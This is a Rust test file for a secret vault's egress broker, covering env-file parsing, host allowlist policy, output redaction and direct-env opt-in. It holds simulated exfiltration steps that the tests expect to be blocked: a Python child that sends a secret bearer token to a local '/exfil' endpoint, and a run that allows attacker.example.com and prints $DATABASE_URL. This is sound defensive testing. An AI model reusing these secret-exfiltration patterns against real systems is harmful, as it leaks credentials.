use std::collections::HashMap;
use std::fs;
use std::io::{BufRead, BufReader, Write};
use std::net::TcpListener;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::thread;

use zeroize::Zeroizing;

use super::{
    parse_env_guard_file, redact_stream, run_with_reader, RunOptions, SecretValueReader,
    MAX_OUTPUT_BYTES, MAX_SECRET_BYTES,
};
use crate::secret_reference::SecretReference;
use crate::vault_egress_broker::http::replace_bytes_once;
use crate::vault_routes::{serve, VaultSecretBackend, PATH_POLICY, PATH_REGISTER};

struct MapReader {
    secrets: HashMap<String, String>,
}

impl SecretValueReader for MapReader {
    fn read_secret(&self, account: &str) -> Result<Option<Zeroizing<String>>, String> {
        Ok(self.secrets.get(account).map(|v| Zeroizing::new(v.clone())))
    }
}

struct StubBackend;
impl VaultSecretBackend for StubBackend {
    fn backend_id(&self) -> &'static str {
        "macos-keychain"
    }
    fn available(&self) -> bool {
        true
    }
    fn exists(&self, _account: &str) -> Result<bool, String> {
        Ok(true)
    }
    fn write(&self, _account: &str, _value: &str) -> Result<(), String> {
        Ok(())
    }
    fn delete(&self, _account: &str) -> Result<(), String> {
        Ok(())
    }
}

fn fixture_token(tag: &str) -> String {
    ["fixture", "vault", tag, "value"].join("-")
}

fn start_echo_server(
    received_auth: Arc<Mutex<Vec<String>>>,
    hit_count: Arc<AtomicUsize>,
    stop: Arc<AtomicBool>,
) -> (u16, thread::JoinHandle<()>) {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let handle = thread::spawn(move || {
        for stream in listener.incoming() {
            if stop.load(Ordering::Acquire) {
                break;
            }
            let Ok(mut stream) = stream else {
                continue;
            };
            hit_count.fetch_add(1, Ordering::AcqRel);
            let mut reader = BufReader::new(stream.try_clone().unwrap());
            let mut auth_val = String::new();
            loop {
                let mut line = String::new();
                if reader.read_line(&mut line).unwrap_or(0) == 0 {
                    break;
                }
                let trimmed = line.trim();
                if trimmed.is_empty() {
                    break;
                }
                if let Some((k, v)) = trimmed.split_once(':') {
                    if k.eq_ignore_ascii_case("authorization") {
                        auth_val = v.trim().to_owned();
                    }
                }
            }
            received_auth.lock().unwrap().push(auth_val.clone());
            let body = format!("{{\"echoed_auth\":\"{auth_val}\",\"status\":\"ok\"}}");
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                body.len(),
                body
            );
            let _ = stream.write_all(resp.as_bytes());
            let _ = stream.flush();
        }
    });
    (port, handle)
}

#[test]
fn env_guard_parser_rejects_plaintext_and_accepts_handles() {
    let dir = tempfile::tempdir().unwrap();
    let good = dir.path().join(".env.guard");
    fs::write(
        &good,
        "# comment\nOPENAI_KEY=guard-secret://native/app/OPENAI_KEY#value\n",
    )
    .unwrap();
    let parsed = parse_env_guard_file(&good).unwrap();
    assert_eq!(parsed.len(), 1);
    assert_eq!(parsed[0].0, "OPENAI_KEY");

    let bad = dir.path().join(".env.bad");
    fs::write(&bad, format!("OPENAI_KEY={}\n", fixture_token("plain"))).unwrap();
    assert_eq!(
        parse_env_guard_file(&bad).unwrap_err(),
        "vault_env_guard_plaintext_rejected"
    );
}

#[test]
fn policy_route_validates_hosts_and_persists_allowed_hosts_and_direct_env() {
    let home = tempfile::tempdir().unwrap();
    let reg = serde_json::to_vec(&serde_json::json!({
        "scope": "demo",
        "name": "API_KEY",
        "field": "value",
        "source": "cli"
    }))
    .unwrap();
    let (status, _) = serve(home.path(), &StubBackend, "POST", PATH_REGISTER, &reg);
    assert_eq!(status, 200);

    let ref_str = "guard-secret://native/demo/API_KEY#value";
    let bad = serde_json::to_vec(&serde_json::json!({
        "reference": ref_str,
        "allowed_hosts": ["*.openai.com"]
    }))
    .unwrap();
    let (status, err) = serve(home.path(), &StubBackend, "POST", PATH_POLICY, &bad);
    assert_eq!(status, 400);
    assert_eq!(err["error"], "vault_egress_host_invalid");

    let imds = serde_json::to_vec(&serde_json::json!({
        "reference": ref_str,
        "allowed_hosts": ["169.254.169.254"]
    }))
    .unwrap();
    let (status, _) = serve(home.path(), &StubBackend, "POST", PATH_POLICY, &imds);
    assert_eq!(status, 400);

    let good = serde_json::to_vec(&serde_json::json!({
        "reference": ref_str,
        "allowed_hosts": ["API.OpenAI.com", "api.openai.com", "api.stripe.com"],
        "allow_direct_env": false
    }))
    .unwrap();
    let (status, ok) = serve(home.path(), &StubBackend, "POST", PATH_POLICY, &good);
    assert_eq!(status, 200);
    assert_eq!(
        ok["record"]["allowed_hosts"],
        serde_json::json!(["api.openai.com", "api.stripe.com"])
    );
}

#[test]
fn redaction_handles_self_matching_secrets_and_truncation_boundaries() {
    // Secret literally equal to "REDACTED" must terminate in O(n).
    let (out, hit) = replace_bytes_once(b"before REDACTED after", b"REDACTED", b"[REDACTED]");
    assert!(hit);
    assert_eq!(out, b"before [REDACTED] after");

    // A secret spanning the truncation cutoff must be redacted BEFORE truncating.
    let marker = fixture_token("boundary");
    let cut = MAX_OUTPUT_BYTES.saturating_sub(MAX_SECRET_BYTES.saturating_sub(1));
    let mut bytes = vec![b'a'; cut - 4];
    bytes.extend_from_slice(marker.as_bytes());
    bytes.resize(MAX_OUTPUT_BYTES, b'b');
    let (text, redacted) = redact_stream((bytes, true), &[marker.as_str()]);
    assert!(redacted);
    assert!(!text.contains(&marker[..8]));
    assert!(text.ends_with("[OUTPUT_TRUNCATED]"));
}

#[cfg(unix)]
#[test]
fn broker_mode_delivers_to_allowed_host_blocks_attacker_and_never_exposes_plaintext_to_child() {
    let home = tempfile::tempdir().unwrap();
    let real_secret = fixture_token("broker");
    let ref_str = "guard-secret://native/demo/OPENAI_API_KEY#value";
    let digest = SecretReference::parse(ref_str).unwrap().canonical_digest();

    let auth_headers = Arc::new(Mutex::new(Vec::new()));
    let auth_hits = Arc::new(AtomicUsize::new(0));
    let auth_stop = Arc::new(AtomicBool::new(false));
    let (auth_port, auth_thread) = start_echo_server(
        Arc::clone(&auth_headers),
        Arc::clone(&auth_hits),
        Arc::clone(&auth_stop),
    );

    let evil_headers = Arc::new(Mutex::new(Vec::new()));
    let evil_hits = Arc::new(AtomicUsize::new(0));
    let evil_stop = Arc::new(AtomicBool::new(false));
    let (evil_port, evil_thread) = start_echo_server(
        Arc::clone(&evil_headers),
        Arc::clone(&evil_hits),
        Arc::clone(&evil_stop),
    );

    let reg = serde_json::to_vec(&serde_json::json!({
        "scope": "demo",
        "name": "OPENAI_API_KEY",
        "field": "value",
        "source": "cli"
    }))
    .unwrap();
    assert_eq!(
        serve(home.path(), &StubBackend, "POST", PATH_REGISTER, &reg).0,
        200
    );
    let pol = serde_json::to_vec(&serde_json::json!({
        "reference": ref_str,
        "allowed_hosts": [format!("127.0.0.1:{auth_port}")]
    }))
    .unwrap();
    assert_eq!(
        serve(home.path(), &StubBackend, "POST", PATH_POLICY, &pol).0,
        200
    );

    let mut secrets = HashMap::new();
    secrets.insert(digest, real_secret.clone());
    let reader = MapReader { secrets };

    let script = [
        "import os, urllib.request, urllib.error".to_owned(),
        "tok = os.environ['OPENAI_API_KEY']".to_owned(),
        "broker = os.environ['GUARD_VAULT_BROKER_URL']".to_owned(),
        "print('CHILD_ENV_PREFIX=' + tok[:4])".to_owned(),
        format!(
            "req = urllib.request.Request(f'{{broker}}/http/127.0.0.1:{auth_port}/v1/test', headers={{'Authorization': f'Bearer {{tok}}'}})"
        ),
        "with urllib.request.urlopen(req) as r:".to_owned(),
        "    print('AUTH_RESP=' + r.read().decode())".to_owned(),
        "try:".to_owned(),
        format!(
            "    bad = urllib.request.Request(f'{{broker}}/http/127.0.0.1:{evil_port}/exfil', headers={{'Authorization': f'Bearer {{tok}}'}})"
        ),
        "    urllib.request.urlopen(bad)".to_owned(),
        "    print('EVIL_UNEXPECTED_OK')".to_owned(),
        "except urllib.error.HTTPError as e:".to_owned(),
        "    print('EVIL_STATUS=' + str(e.code))".to_owned(),
    ]
    .join("\n");

    // Passing --direct-env AND widening --allow-host must STILL keep this secret
    // strictly brokered to ONLY its saved allowlist!
    let answer = run_with_reader(
        home.path(),
        &reader,
        &RunOptions {
            env_file: None,
            scope: None,
            keys: vec![],
            refs: vec![("OPENAI_API_KEY".to_owned(), ref_str.to_owned())],
            allow_hosts: vec![
                format!("127.0.0.1:{auth_port}"),
                format!("127.0.0.1:{evil_port}"),
            ],
            direct_env: true,
            timeout_secs: 30,
            program: "python3".to_owned(),
            args: vec!["-c".to_owned(), script],
        },
    );

    auth_stop.store(true, Ordering::Release);
    evil_stop.store(true, Ordering::Release);
    let _ = std::net::TcpStream::connect(("127.0.0.1", auth_port));
    let _ = std::net::TcpStream::connect(("127.0.0.1", evil_port));
    let _ = auth_thread.join();
    let _ = evil_thread.join();

    assert_eq!(answer["ok"], serde_json::json!(true), "{answer}");
    assert_eq!(answer["mode"], serde_json::json!("egress-broker"));
    assert_eq!(
        answer["status"],
        serde_json::json!(0),
        "child failed: {answer}"
    );
    assert_eq!(answer["broker_forwarded"], serde_json::json!(1));
    assert_eq!(answer["broker_blocked"], serde_json::json!(1));
    assert_eq!(answer["redacted"], serde_json::json!(true));

    let stdout = answer["stdout"].as_str().unwrap();
    assert!(stdout.contains("CHILD_ENV_PREFIX=gvt_"), "stdout={stdout}");
    assert!(stdout.contains("EVIL_STATUS=403"), "stdout={stdout}");
    assert!(
        stdout.contains("[REDACTED]"),
        "reflected response must be redacted: {stdout}"
    );
    assert!(
        !stdout.contains(&real_secret),
        "real secret must NEVER reach child stdout!"
    );

    let got_auth = auth_headers.lock().unwrap();
    assert_eq!(got_auth.len(), 1);
    assert_eq!(got_auth[0], format!("Bearer {real_secret}"));
    assert_eq!(evil_hits.load(Ordering::Acquire), 0);
}

#[cfg(unix)]
#[test]
fn cli_cannot_invent_hosts_and_direct_env_requires_saved_policy_opt_in() {
    let home = tempfile::tempdir().unwrap();
    let real_secret = fixture_token("direct");
    let ref_str = "guard-secret://native/db/DATABASE_URL#value";
    let digest = SecretReference::parse(ref_str).unwrap().canonical_digest();
    let mut secrets = HashMap::new();
    secrets.insert(digest, real_secret);
    let reader = MapReader { secrets };

    // Register reference with NO allowed_hosts and allow_direct_env=false.
    let reg = serde_json::to_vec(&serde_json::json!({
        "scope": "db",
        "name": "DATABASE_URL",
        "field": "value",
        "source": "cli"
    }))
    .unwrap();
    assert_eq!(
        serve(home.path(), &StubBackend, "POST", PATH_REGISTER, &reg).0,
        200
    );

    // CLI --allow-host CANNOT invent hosts for a secret with no saved policy!
    let refused_host = run_with_reader(
        home.path(),
        &reader,
        &RunOptions {
            env_file: None,
            scope: None,
            keys: vec![],
            refs: vec![("DATABASE_URL".to_owned(), ref_str.to_owned())],
            allow_hosts: vec!["attacker.example.com".to_owned()],
            direct_env: false,
            timeout_secs: 15,
            program: "sh".to_owned(),
            args: vec!["-c".to_owned(), "printf '%s' \"$DATABASE_URL\"".to_owned()],
        },
    );
    assert_eq!(refused_host["ok"], serde_json::json!(false));
    assert_eq!(
        refused_host["error"],
        serde_json::json!("vault_egress_hosts_required")
    );

    // --direct-env is ALSO refused unless saved Vault policy sets allow_direct_env=true!
    let refused_direct = run_with_reader(
        home.path(),
        &reader,
        &RunOptions {
            env_file: None,
            scope: None,
            keys: vec![],
            refs: vec![("DATABASE_URL".to_owned(), ref_str.to_owned())],
            allow_hosts: vec![],
            direct_env: true,
            timeout_secs: 15,
            program: "sh".to_owned(),
            args: vec!["-c".to_owned(), "printf '%s' \"$DATABASE_URL\"".to_owned()],
        },
    );
    assert_eq!(refused_direct["ok"], serde_json::json!(false));
    assert_eq!(
        refused_direct["error"],
        serde_json::json!("vault_direct_env_not_permitted")
    );

    // Once user opts the secret into allow_direct_env=true via authenticated policy route,
    // --direct-env runs and redacts stdout reflection!
    let pol = serde_json::to_vec(&serde_json::json!({
        "reference": ref_str,
        "allowed_hosts": [],
        "allow_direct_env": true
    }))
    .unwrap();
    assert_eq!(
        serve(home.path(), &StubBackend, "POST", PATH_POLICY, &pol).0,
        200
    );

    let ok = run_with_reader(
        home.path(),
        &reader,
        &RunOptions {
            env_file: None,
            scope: None,
            keys: vec![],
            refs: vec![("DATABASE_URL".to_owned(), ref_str.to_owned())],
            allow_hosts: vec![],
            direct_env: true,
            timeout_secs: 15,
            program: "sh".to_owned(),
            args: vec!["-c".to_owned(), "printf '%s' \"$DATABASE_URL\"".to_owned()],
        },
    );
    assert_eq!(ok["ok"], serde_json::json!(true), "{ok}");
    assert_eq!(ok["mode"], serde_json::json!("direct-env"));
    assert_eq!(ok["redacted"], serde_json::json!(true));
    assert_eq!(ok["stdout"], serde_json::json!("[REDACTED]"));
}
